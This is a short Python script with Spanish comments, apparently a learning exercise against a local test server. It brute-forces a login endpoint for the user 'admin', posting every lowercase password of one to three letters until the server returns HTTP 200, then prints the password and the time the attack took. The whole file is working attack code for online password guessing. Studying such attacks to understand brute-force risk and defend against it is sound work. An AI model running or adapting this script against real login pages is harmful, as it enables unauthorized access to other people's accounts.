import requests
import itertools
import string
import time

url = "http://127.0.0.1:8000/login"
letras = string.ascii_lowercase # Contiene todo lo del abecedario

print("Iniciando ataque de fuerza bruta con Itertools...")
inicio = time.time()

encontrado = False

# Probamos longitudes de contraseñas de 1 a 3 letras
for longitud in range(1, 4):
    # itertools.product hace las combinaciones en automatico
    for combinacion in itertools.product(letras, repeat=longitud):
        
        # itertools devuelve una tupla ('e', 'c', 'o'), esto lo une en una palabra
        intento = "".join(combinacion)
        
        print("Probando clave:", intento, "    ", end="\r")
        
        datos = {"username": "admin", "password": intento}
        respuesta = requests.post(url, json=datos)
        
        if respuesta.status_code == 200:
            print(f"\n\n¡Chevere! La clave es: {intento}")
            encontrado = True
            break
            
    if encontrado:
        break

fin = time.time()
tiempo_total = round(fin - inicio, 2)
print(f"El ataque tardó {tiempo_total} segundos.")